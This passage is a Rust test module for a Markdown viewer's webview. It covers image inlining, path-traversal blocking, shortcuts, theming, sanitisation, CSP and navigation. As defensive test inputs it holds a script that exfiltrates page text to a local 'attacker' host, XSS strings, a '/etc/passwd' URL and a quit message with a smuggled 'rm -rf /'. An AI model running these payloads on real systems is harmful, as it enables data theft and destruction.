        assert_eq!(inlined, None, "offline mode must not download anything");
    }

    #[test]
    fn resolve_local_images_subdirectory_paths() {
        // Simulate the real-world scenario: images in subdirectories
        let dir = std::env::temp_dir().join("mdr_test_webview_subdir");
        let img_dir = dir.join("assets").join("screenshots");
        std::fs::create_dir_all(&img_dir).unwrap();

        // Create a real PNG file in subdirectory
        let png_path = img_dir.join("chart.png");
        let mut img = image::RgbaImage::new(2, 2);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(&png_path).unwrap();

        // This is what comrak generates from ![alt](assets/screenshots/chart.png)
        let html = r#"<img src="assets/screenshots/chart.png" alt="Revenue chart" />"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "PNG in subdirectory should be resolved to data URI, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(result.contains("<img"), "Should still be an img tag");
        assert!(
            result.contains("alt=\"Revenue chart\""),
            "Alt text should be preserved"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_empty_base_dir() {
        // When file_path.parent() is empty (bare filename), base_dir is ""
        // This should still work for files that exist relative to CWD
        let dir = std::env::temp_dir().join("mdr_test_webview_empty_base");
        std::fs::create_dir_all(&dir).unwrap();

        let png_path = dir.join("test.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([0, 255, 0, 255]));
        img.save(&png_path).unwrap();

        // With proper base_dir, it should work
        let html = r#"<img src="test.png" alt="test" />"#;
        let result = resolve_local_images(html, &dir);
        assert!(
            result.contains("data:image/png;base64,"),
            "Should resolve with proper base_dir, got: {}",
            &result[..result.len().min(200)]
        );

        // With empty base_dir, the file won't be found (unless CWD happens to match)
        let empty = std::path::PathBuf::from("");
        let result2 = resolve_local_images(html, &empty);
        // This will likely NOT find the file since CWD != dir
        // The tag should be returned unchanged
        assert!(
            result2.contains("src=\"test.png\"") || result2.contains("data:image/png;base64,"),
            "With empty base_dir, should either find file or return original, got: {}",
            &result2[..result2.len().min(200)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_comrak_output_format() {
        // Test with the exact HTML format comrak produces from markdown images
        let dir = std::env::temp_dir().join("mdr_test_webview_comrak_format");
        let screenshots_dir = dir.join("assets").join("screenshots");
        std::fs::create_dir_all(&screenshots_dir).unwrap();

        let png_path = screenshots_dir.join("revenue.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([0, 0, 255, 255]));
        img.save(&png_path).unwrap();

        // Comrak generates self-closing tags with alt attribute
        let html = r#"<p><img src="assets/screenshots/revenue.png" alt="Monthly Revenue Growth — Jan 2023 to Feb 2026" /></p>"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "Comrak-style img tag should be resolved, got: {}",
            &result[..result.len().min(300)]
        );
        assert!(
            result.contains("alt=\"Monthly Revenue Growth"),
            "Alt text with special chars should be preserved"
        );
        assert!(
            result.contains("<p>") && result.contains("</p>"),
            "Surrounding <p> tags should be preserved"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_multiple_images_in_html() {
        // Test multiple images in a single HTML string
        let dir = std::env::temp_dir().join("mdr_test_webview_multi_img");
        std::fs::create_dir_all(&dir).unwrap();

        for name in &["a.png", "b.png"] {
            let path = dir.join(name);
            let mut img = image::RgbaImage::new(1, 1);
            img.put_pixel(0, 0, image::Rgba([128, 128, 128, 255]));
            img.save(&path).unwrap();
        }

        let html = r#"<p><img src="a.png" alt="A" /></p><p><img src="b.png" alt="B" /></p>"#;
        let result = resolve_local_images(html, &dir);

        // Both images should be resolved
        let count = result.matches("data:image/png;base64,").count();
        assert_eq!(
            count,
            2,
            "Both images should be resolved to data URIs, got {} matches in: {}",
            count,
            &result[..result.len().min(300)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn rasterize_svg_to_png_data_uri_basic() {
        let dir = std::env::temp_dir().join("mdr_test_rasterize_svg");
        std::fs::create_dir_all(&dir).unwrap();

        let svg = r#"<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="50" height="50"><circle cx="25" cy="25" r="20" fill="blue"/></svg>"#;
        let path = dir.join("test.svg");
        std::fs::write(&path, svg).unwrap();

        let result = rasterize_svg_to_png_data_uri(&path).unwrap();
        assert!(result.starts_with("data:image/png;base64,"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_allows_a_parent_directory_inside_the_project() {
        // `docs/page.md` referencing `../images/logo.png` is the layout #61 is
        // about: legitimate, and previously blocked.
        let dir = std::env::temp_dir().join("mdr_test_webview_project_images");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".git")).unwrap();
        std::fs::create_dir_all(dir.join("docs")).unwrap();
        std::fs::create_dir_all(dir.join("images")).unwrap();

        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([1, 2, 3, 255]));
        img.save(dir.join("images/logo.png")).unwrap();

        let html = r#"<img src="../images/logo.png" alt="logo">"#;
        let result = resolve_local_images(html, &dir.join("docs"));

        assert!(
            result.contains("data:image/png;base64,"),
            "An image of the enclosing project must be inlined, got: {}",
            &result[..result.len().min(200)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_blocks_traversal_out_of_the_project() {
        // Same widening as above, but the target sits outside the project: the
        // guard must still refuse it.
        let dir = std::env::temp_dir().join("mdr_test_webview_project_escape");
        let _ = std::fs::remove_dir_all(&dir);
        let proj = dir.join("proj");
        std::fs::create_dir_all(proj.join(".git")).unwrap();
        std::fs::create_dir_all(proj.join("docs")).unwrap();

        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(dir.join("secret.png")).unwrap();

        let html = r#"<img src="../../secret.png" alt="secret">"#;
        let result = resolve_local_images(html, &proj.join("docs"));

        assert!(
            !result.contains("data:image/png;base64,"),
            "Escaping the project must stay blocked, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(result.contains(r#"src="../../secret.png""#), "{}", result);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_blocks_path_traversal() {
        let dir = std::env::temp_dir().join("mdr_test_webview_traversal");
        let subdir = dir.join("docs");
        std::fs::create_dir_all(&subdir).unwrap();

        // Create a file OUTSIDE the subdir (in parent)
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(dir.join("secret.png")).unwrap();

        // Try to access it via path traversal from subdir
        let html = r#"<img src="../secret.png" alt="secret">"#;
        let result = resolve_local_images(html, &subdir);

        // Should NOT resolve to data URI — the path escapes subdir
        assert!(
            !result.contains("data:image/png;base64,"),
            "Path traversal should be blocked, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(
            result.contains("src=\"../secret.png\""),
            "Original src should be preserved when blocked"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    // --- keyboard shortcuts (webview backend) ---

    #[test]
    fn no_two_shortcuts_claim_the_same_binding() {
        let mut seen: Vec<&str> = Vec::new();
        for sc in SHORTCUTS {
            for binding in sc.bindings {
                assert!(
                    !seen.contains(binding),
                    "binding {:?} is claimed twice (second time by action {:?})",
                    binding,
                    sc.action
                );
                seen.push(binding);
            }
        }
    }

    #[test]
    fn every_shortcut_binding_is_a_canonical_token() {
        for sc in SHORTCUTS {
            for binding in sc.bindings {
                let key = binding.strip_prefix("mod+").unwrap_or(binding);
                assert!(!key.is_empty(), "empty key in action {:?}", sc.action);
                // Multi-character keys are DOM key names and must be lowercased,
                // so the JS dispatcher can match them after toLowerCase().
                assert!(
                    key.chars().count() == 1 || key == key.to_lowercase(),
                    "multi-char binding {:?} must be lowercase (action {:?})",
                    binding,
                    sc.action
                );
            }
        }
    }

    #[test]
    fn keyboard_script_exposes_a_handler_for_every_shortcut_action() {
        let script = keyboard_script();
        for sc in SHORTCUTS {
            assert!(
                script.contains(&format!("{}:", sc.action)),
                "{:?} is bound to {:?} but has no handler in window.mdrActions",
                sc.action,
                sc.bindings
            );
        }
    }

    #[test]
    fn keyboard_script_embeds_the_shortcut_table() {
        let script = keyboard_script();
        for sc in SHORTCUTS {
            assert!(
                script.contains(&format!(r#""action":"{}""#, sc.action)),
                "action {:?} missing from the embedded binding table",
                sc.action
            );
            for binding in sc.bindings {
                assert!(
                    script.contains(&format!(r#""{binding}""#)),
                    "binding {binding:?} missing from the embedded binding table"
                );
            }
        }
    }

    #[test]
    fn the_theme_toggle_stays_on_a_bare_key() {
        // It was `Ctrl/Cmd+D`, which the common terminals bind to splitting a
        // pane. Keeping the three backends on one bare key is the decision this
        // pins, so putting a modifier back should fail here.
        let toggle = SHORTCUTS
            .iter()
            .find(|sc| sc.action == "toggleTheme")
            .expect("the theme toggle should be in the shortcut table");
        assert_eq!(toggle.bindings, &["t"]);
    }

    #[test]
    fn bare_letter_shortcuts_do_not_fire_while_typing_in_the_search_field() {
        // Bare keys like j/k/g/n would otherwise be swallowed as navigation
        // the moment the user types them into the search input.
        for sc in SHORTCUTS {
            let bare_letter = sc
                .bindings
                .iter()
                .any(|b| !b.starts_with("mod+") && b.chars().count() == 1);
            if bare_letter {
                assert!(
                    !sc.fires_while_typing,
                    "action {:?} binds a bare key and must not fire while typing",
                    sc.action
                );
            }
        }
        let script = keyboard_script();
        assert!(
            script.contains("firesWhileTyping"),
            "dispatcher must honour the firesWhileTyping flag"
        );
    }

    #[test]
    fn quit_shortcut_asks_the_native_window_to_close() {
        let script = keyboard_script();
        // JavaScript cannot close a wry window on its own; it must go through IPC.
        assert!(
            script.contains("ipc.postMessage") && script.contains(IPC_QUIT),
            "quit must post the {IPC_QUIT:?} IPC message, got: {script}"
        );
    }

    #[test]
    fn help_overlay_documents_every_shortcut() {
        let help = build_shortcuts_help_html();
        for sc in SHORTCUTS {
            assert!(
                help.contains(sc.description),
                "help overlay is missing the description of {:?}",
                sc.action
            );
        }
    }

    #[test]
    fn shortcut_labels_reach_the_overlay_and_are_not_empty() {
        // Renamed from a promise it did not keep: it asserted nothing about
        // escaping. That belongs to `escape_html`, tested below on its own.
        let help = build_shortcuts_help_html();
        assert!(
            !help.contains("<kbd></kbd>"),
            "shortcut labels must not render empty, got: {help}"
        );
        for sc in SHORTCUTS {
            assert!(
                help.contains(&escape_html(sc.label)),
                "{:?} is missing from the overlay",
                sc.label
            );
        }
    }

    #[test]
    fn escape_html_neutralises_the_characters_that_would_break_the_markup() {
        // The overlay interpolates labels and descriptions into HTML, so the
        // characters that close a tag or open an entity have to come out inert.
        assert_eq!(escape_html("a < b & c > d"), "a &lt; b &amp; c &gt; d");
        // Quotes are deliberately left alone: labels land in element *text*
        // (`<kbd>…</kbd>`, `<td>…</td>`), never in an attribute value, and text
        // content does not end at a quote. What matters is that the tag cannot
        // be closed early.
        assert_eq!(
            escape_html(r#"<img src=x onerror="alert(1)">"#),
            r#"&lt;img src=x onerror="alert(1)"&gt;"#
        );
        assert_eq!(escape_html("nothing to do"), "nothing to do");
        assert_eq!(
            escape_html("&amp;"),
            "&amp;amp;",
            "an ampersand is escaped once, not interpreted"
        );
    }

    #[test]
    fn build_html_wires_up_the_keyboard_layer() {
        let html = build_html("<p>Hello</p>", &[]);
        assert!(
            html.contains("window.mdrActions"),
            "generated page must include the keyboard action table"
        );
        assert!(
            html.contains("shortcuts-overlay"),
            "generated page must include the shortcuts help overlay"
        );
    }

    // --- theme toggle ---

    /// The opening `<html ...>` tag of a page, and nothing else.
    ///
    /// Searching the whole document for `data-theme` would pass on any page:
    /// the stylesheet carries `html[data-theme="dark"]` selectors whatever the
    /// setting. Only the tag says which scheme the page opens in.
    fn html_tag(page: &str) -> &str {
        let start = page
            .find("<html")
            .expect("a page should have an <html> tag");
        let end = page[start..].find('>').expect("unterminated <html> tag") + start;
        &page[start..=end]
    }

    #[test]
    fn a_code_block_gets_a_copy_button() {
        // `gui` has had one on every code block; `web` had none.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        assert!(
            page.contains("addCopyButtons"),
            "the buttons should be built"
        );
        assert!(page.contains(".copy-btn"), "the button needs its style");
        assert!(
            page.contains("clipboard") && page.contains("execCommand"),
            "a webview without the async clipboard still needs a way to copy"
        );
    }

    #[test]
    fn the_copy_button_label_is_not_searchable_text() {
        // The button is inside `.content` so it can sit over its code block,
        // and the search walker took every text node under `.content` — so
        // searching for "Copy" found one match per code block and could put a
        // highlight on a control.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        let walker = page
            .split_once("createTreeWalker")
            .expect("the search walker should be on the page")
            .1;
        let call = &walker[..walker.find(");").unwrap_or(walker.len())];
        assert!(
            !call.contains("NodeFilter.SHOW_TEXT, null"),
            "an unfiltered walker indexes the button label: {call}"
        );
        assert!(
            call.contains("closest('.copy-btn')") && call.contains("FILTER_REJECT"),
            "nodes under the copy button must be rejected: {call}"
        );
    }

    #[test]
    fn the_copy_button_only_claims_success_when_it_copied() {
        // Checking that the words are on the page says nothing about what
        // happens: the first version called `done()` inside a `try` and so
        // said "Copied" whenever `execCommand` returned false, which is how it
        // reports a refusal.
        let page = build_html_with_theme(
            "<pre><code>cargo build</code></pre>",
            &[],
            crate::core::Theme::Auto,
        );
        let script = page
            .split_once("var copy = e.target.closest('.copy-btn')")
            .expect("the copy handler should be on the page")
            .1;
        let handler = &script[..script.find("\n    }});").unwrap_or(script.len())];

        // Each of the three ways this can end reaches its own outcome.
        assert!(
            handler.contains("if (document.execCommand('copy')) { done(); } else { failed(); }"),
            "a refusal must not be reported as a success: {handler}"
        );
        assert!(
            handler.contains("catch (err) {\n            failed();"),
            "an exception must say so too: {handler}"
        );
        assert!(
            handler.contains("writeText(text).then(done, failed)"),
            "a rejected promise must reach the same failure: {handler}"
        );
        // And the textarea goes, however the attempt ended.
        assert!(
            handler.contains("finally {\n            // Even after an exception")
                && handler.contains("removeChild(area)"),
            "the textarea must be removed even after an exception: {handler}"
        );
    }

    #[test]
    fn a_reload_puts_the_copy_buttons_back() {
        // The swap replaces `.content`, which throws the buttons away with it.
        let dir = tempfile::tempdir().unwrap();
        let js = document_swap_script("```sh\ncargo build\n```\n", dir.path());
        assert!(
            js.contains("addCopyButtons"),
            "live reload should restore them: {js}"
        );
    }

    #[test]
    fn a_forced_theme_reaches_the_page_itself() {
        // `--theme light` used to stop at the terminal backend: the flag was
        // accepted, and the window still followed the system scheme.
        for (setting, expected) in [
            (crate::core::Theme::Dark, "dark"),
            (crate::core::Theme::Light, "light"),
        ] {
            let page = build_html_with_theme("<p>hi</p>", &[], setting);
            assert_eq!(
                html_tag(&page),
                format!(r#"<html data-theme="{expected}">"#),
                "{setting:?} should open the page in that scheme"
            );
        }
    }

    #[test]
    fn auto_leaves_the_page_to_the_system_scheme() {
        // No attribute, so the `prefers-color-scheme` rules decide — which is
        // what a reader who passed no flag gets, and what `t` then toggles
        // away from.
        let page = build_html_with_theme("<p>hi</p>", &[], crate::core::Theme::Auto);
        assert_eq!(html_tag(&page), "<html>");
    }

    #[test]
    fn a_forced_theme_also_settles_the_code_colours() {
        // The page palette and the syntax highlighting are two stylesheets. A
        // forced scheme has to reach both, or code blocks keep the system's.
        let page = build_html_with_theme(
            "<pre><code>fn main() {}</code></pre>",
            &[],
            crate::core::Theme::Light,
        );
        assert_eq!(html_tag(&page), r#"<html data-theme="light">"#);
        // Not `contains("hljs")`, and not the generic `html[data-theme=...]`
        // either: the first only says the library is on the page and the second
        // comes from the document stylesheet. What has to be there is a
        // highlighting rule scoped to the theme — drop
        // `theme_override_css(HIGHLIGHT_CSS)` and only this assertion notices.
        let scoped_highlighting = page
            .lines()
            .flat_map(|line| line.split('}'))
            .any(|rule| rule.contains(r#"html[data-theme="light"]"#) && rule.contains(".hljs"));
        assert!(
            scoped_highlighting,
            "no .hljs rule is scoped to the light theme, so code keeps the system colours"
        );
    }

    #[test]
    fn a_mermaid_page_initialises_on_the_page_theme_not_the_system_one() {
        // Mermaid used to read `prefers-color-scheme` directly, so with
        // `--theme light` on a dark desktop the page came out light and the
        // diagrams dark. It now reads the attribute first and only falls back
        // to the media query when there is none.
        //
        // This covers initialisation only. A diagram already drawn is not
        // recoloured by `t`, and neither is a native SVG produced by
        // `core::mermaid`, which carries its own colours.
        let page = build_html_with_theme(
            r#"<div class="mermaid">graph TD; A-->B;</div>"#,
            &[],
            crate::core::Theme::Light,
        );
        // The bundled library mentions `mermaid.initialize` itself, so it is the
        // last occurrence — mdr's own call, emitted after the bundle — that is
        // the one under test.
        let init = page
            .rfind("mermaid.initialize")
            .map(|i| &page[i..(i + 300).min(page.len())])
            .expect("a mermaid page should initialise it");
        assert!(
            init.contains("data-theme"),
            "mermaid should read the page theme first, got: {init}"
        );
        assert!(
            init.find("data-theme") < init.find("matchMedia"),
            "the page theme has to be consulted before the system one: {init}"
        );
    }

    #[test]
    fn the_real_stylesheet_yields_an_override_for_both_themes() {
        // The tests around this one feed it hand-written CSS. This one feeds it
        // what the page actually gets, so a change to how the stylesheet is
        // generated cannot silently stop the toggle from finding a theme.
        let out = theme_override_css(&crate::core::markdown::github_css());
        for theme in ["dark", "light"] {
            let marker = format!("[data-theme=\"{theme}\"]");
            assert!(
                out.contains(&marker),
                "no rules scoped to the {theme} theme in:\n{out}"
            );
            let scoped: Vec<&str> = out.lines().filter(|l| l.contains(&marker)).collect();
            assert!(
                scoped.iter().any(|l| l.contains("--bg")),
                "the {theme} override should carry the palette, got: {scoped:?}"
            );
        }
    }

    #[test]
    fn theme_override_css_scopes_dark_rules_under_a_data_attribute() {
        let css = "@media (prefers-color-scheme: dark) { .foo { color: red; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="dark"] .foo"#),
            "dark media rules must be re-emitted under the dark data-theme, got: {out}"
        );
        assert!(
            !out.contains("@media"),
            "overrides must not stay behind a media query, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_replaces_the_root_selector_instead_of_nesting_it() {
        let css = "@media (prefers-color-scheme: light) { :root { --bg: #fff; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="light"] { --bg: #fff; }"#),
            ":root must become the themed root itself, got: {out}"
        );
        assert!(
            !out.contains(":root"),
            ":root must not survive in the override, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_handles_comma_separated_selectors() {
        let css = "@media (prefers-color-scheme: dark) { .a, .b { color: red; } }";
        let out = theme_override_css(css);
        assert!(
            out.contains(r#"html[data-theme="dark"] .a,html[data-theme="dark"] .b"#),
            "every selector in a list must be scoped, got: {out}"
        );
    }

    #[test]
    fn theme_override_css_ignores_non_theme_media_queries() {
        let css = "@media print { .a { color: red; } } @media (prefers-color-scheme: dark) { .b { color: blue; } }";
        let out = theme_override_css(css);
        assert!(
            !out.contains(".a"),
            "unrelated media queries must be left alone, got: {out}"
        );
        assert!(
            out.contains(".b"),
            "theme rules must be picked up, got: {out}"
        );
    }

    #[test]
    fn theme_toggle_overrides_cover_both_the_page_and_the_code_theme() {
        let html = build_html("<p><pre><code>x</code></pre></p>", &[]);
        assert!(
            html.contains(r#"html[data-theme="dark"]"#)
                && html.contains(r#"html[data-theme="light"]"#),
            "both themes must be available as explicit overrides"
        );
    }

    // --- IPC ---

    #[test]
    fn quit_request_is_recognised() {
        assert!(is_quit_request(IPC_QUIT));
    }

    // --- document sanitisation (#62) ---

    #[test]
    fn the_exfiltration_payload_does_not_survive_the_pipeline() {
        // The exact document from the report: a raw <script> in the Markdown
        // that navigates the window to an attacker-controlled host.
        let markdown = concat!(
            "# Notes\n\n",
            "<script>location.href=\"http://127.0.0.1:8765/exfil?d=\"",
            "+encodeURIComponent(document.body.innerText.slice(0,40));</script>\n",
        );
        let body = sanitize_document_html(&parse_markdown(markdown));
        let page = build_html(&body, &[]);

        assert!(!body.contains("127.0.0.1:8765"), "{body}");
        assert!(!body.contains("location.href"), "{body}");
        assert!(!page.contains("127.0.0.1:8765"), "payload reached the page");
        assert!(!page.contains("encodeURIComponent(document.body"), "{page}");
        assert!(
            page.contains("Notes"),
            "the document itself must still render"
        );
    }

    #[test]
    fn build_html_sanitises_the_body_on_its_own() {
        // Even a caller that forgets to sanitise cannot inject a script.
        let page = build_html(r"<p>hi</p><script>alert(1)</script>", &[]);
        assert!(!page.contains("alert(1)"), "{page}");
        assert!(page.contains("<p>hi</p>"));
    }

    #[test]
    fn build_html_keeps_the_scripts_of_mdr_itself() {
        // The sanitiser runs on the document only: mdr's own inline scripts
        // must be untouched, or the page loses search, shortcuts and zoom.
        let page = build_html("<p>hi</p><pre><code>x</code></pre>", &[]);
        assert!(page.contains("window.mdrActions"), "keyboard layer missing");
        assert!(page.contains("window.searchNav"), "search layer missing");
        assert!(
            page.contains("hljs.highlightAll();"),
            "highlighting missing"
        );
        assert!(page.contains("expand-overlay"), "image zoom missing");
    }

    #[test]
    fn build_html_hardens_the_csp() {
        let page = build_html("<p>hi</p>", &[]);
        for directive in [
            "default-src 'none'",
            "object-src 'none'",
            "frame-src 'none'",
            "form-action 'none'",
            "base-uri 'none'",
            "connect-src 'none'",
            // Local images are inlined, so this one has to stay.
            "img-src data:",
        ] {
            assert!(page.contains(directive), "CSP misses {directive}: {page}");
        }
    }

    #[test]
    fn a_mermaid_diagram_still_reaches_the_page() {
        let md = "```mermaid\ngraph LR\n  A-->B\n```";
        let page = build_html(&parse_markdown(md), &[]);
        assert!(
            page.contains("mermaid-diagram")
                || page.contains("mermaid-error")
                || page.contains("mermaid-fallback")
                || page.contains(r#"class="mermaid""#),
            "sanitisation must not eat the Mermaid output"
        );
    }

    #[test]
    fn the_live_reload_script_carries_sanitised_html() {
        let dir = std::env::temp_dir();
        let js = document_swap_script("<script>alert(1)</script>\n\n# Title\n", &dir);
        assert!(!js.contains("alert(1)"), "{js}");
        assert!(js.contains("Title"), "{js}");
        assert!(js.contains(".content"), "{js}");
    }

    #[test]
    fn the_anchor_script_escapes_its_argument() {
        // The anchor comes from the document, so it has to be escaped, not
        // concatenated: the quote must come out backslashed.
        let js = scroll_to_anchor_script("a\");alert(1);//");
        assert!(js.contains(r#"getElementById("a\");alert(1);//")"#), "{js}");
    }

    #[test]
    fn percent_encoded_utf8_paths_keep_their_unicode_characters() {
        for (encoded, expected) in [
            ("caf%C3%A9.md", "café.md"),
            ("%E6%97%A5%E6%9C%AC.md", "日本.md"),
            ("%F0%9F%93%9D.md", "📝.md"),
            ("café%20notes.md", "café notes.md"),
            ("caf%c3%a9.md", "café.md"),
        ] {
            assert_eq!(percent_decode(encoded), expected, "{encoded}");
        }
    }

    #[test]
    fn percent_encoded_paths_handle_literal_and_invalid_escapes() {
        for (encoded, expected) in [
            ("", ""),
            ("plain+name.md", "plain+name.md"),
            ("a%20b.md", "a b.md"),
            ("%2520.md", "%20.md"),
            ("%", "%"),
            ("%A", "%A"),
            ("%ZZ.md", "%ZZ.md"),
            ("%aé.md", "%aé.md"),
            ("%FF.md", "�.md"),
        ] {
            assert_eq!(percent_decode(encoded), expected, "{encoded}");
        }
    }

    #[test]
    fn percent_encoded_unicode_image_names_are_resolved() {
        let dir = tempfile::tempdir().unwrap();
        let image_path = dir.path().join("café.png");
        image::RgbaImage::new(1, 1).save(&image_path).unwrap();
        let html = r#"<img src="caf%C3%A9.png" alt="coffee">"#;
        let resolved = resolve_local_images(html, dir.path());
        assert!(resolved.contains("data:image/png;base64,"), "{resolved}");
        assert!(!resolved.contains("caf%C3%A9.png"), "{resolved}");

        // Decoding must not bypass the existing image containment boundary.
        let docs = dir.path().join("docs");
        std::fs::create_dir(&docs).unwrap();
        let outside = r#"<img src="%2E%2E/caf%C3%A9.png" alt="outside">"#;
        assert_eq!(resolve_local_images(outside, &docs), outside);
    }

    #[test]
    fn percent_encoded_unicode_markdown_links_name_the_real_file() {
        let dir = tempfile::tempdir().unwrap();
        let current = dir.path().join("index.md");
        let linked = dir.path().join("café.md");
        std::fs::write(&linked, "# Café").unwrap();
        let absolute = format!("file://{}/caf%C3%A9.md", dir.path().display());
        for url in ["caf%C3%A9.md", absolute.as_str()] {
            let decision = navigation_decision(url, &current);
            assert_eq!(decision, NavDecision::OpenDocument(linked.clone()));
            let NavDecision::OpenDocument(path) = decision else {
                unreachable!();
            };
            assert_eq!(std::fs::read_to_string(path).unwrap(), "# Café");
        }
    }

    // --- navigation (#55) ---

    #[test]
    fn the_initial_document_is_allowed_to_load() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(navigation_decision("about:blank", doc), NavDecision::Allow);
        assert_eq!(navigation_decision("", doc), NavDecision::Allow);
    }

    #[test]
    fn http_links_go_to_the_system_browser() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("https://example.com/a", doc),
            NavDecision::OpenExternally("https://example.com/a".to_string())
        );
        assert_eq!(
            navigation_decision("http://example.com/a?b=1#c", doc),
            NavDecision::OpenExternally("http://example.com/a?b=1#c".to_string())
        );
        assert_eq!(
            navigation_decision("mailto:someone@example.com", doc),
            NavDecision::OpenExternally("mailto:someone@example.com".to_string())
        );
    }

    #[test]
    fn anchors_scroll_instead_of_navigating() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("#section-1", doc),
            NavDecision::Anchor("section-1".to_string())
        );
        // WebKit resolves the link against the about:blank base URL first.
        assert_eq!(
            navigation_decision("about:blank#section-1", doc),
            NavDecision::Anchor("section-1".to_string())
        );
    }

    #[test]
    fn a_local_markdown_file_is_opened_in_the_window() {
        let doc = Path::new("/docs/page.md");
        assert_eq!(
            navigation_decision("file:///docs/other.md", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/other.md"))
        );
        assert_eq!(
            navigation_decision("file:///docs/a%20b.markdown", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/a b.markdown"))
        );
        // Relative links, should the engine hand one over unresolved.
        assert_eq!(
            navigation_decision("other.md", doc),
            NavDecision::OpenDocument(PathBuf::from("/docs/other.md"))
        );
    }

    #[test]
    fn everything_else_is_refused() {
        let doc = Path::new("/docs/page.md");
        for url in [
            "file:///etc/passwd",
            "file:///docs/report.pdf",
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:msgbox(1)",
            "ftp://example.com/x",
            "chrome://settings",
        ] {
            assert_eq!(
                navigation_decision(url, doc),
                NavDecision::Block,
                "{url} must be refused"
            );
        }
    }

    #[test]
    fn scheme_detection_does_not_trip_on_paths() {
        assert!(has_scheme("https://example.com"));
        assert!(has_scheme("javascript:alert(1)"));
        assert!(!has_scheme("notes/a:b.md"));
        assert!(!has_scheme("./other.md"));
        assert!(!has_scheme("other.md"));
    }

    #[test]
    fn unknown_ipc_messages_do_not_close_the_window() {
        // The page renders untrusted Markdown; a stray postMessage must not
        // be able to make anything but an exact quit request happen.
        for message in ["", "quit", "mdr:quit\n", " mdr:quit", "mdr:quit; rm -rf /"] {
            assert!(
                !is_quit_request(message),
                "{message:?} must not be treated as a quit request"
            );
        }
    }
}
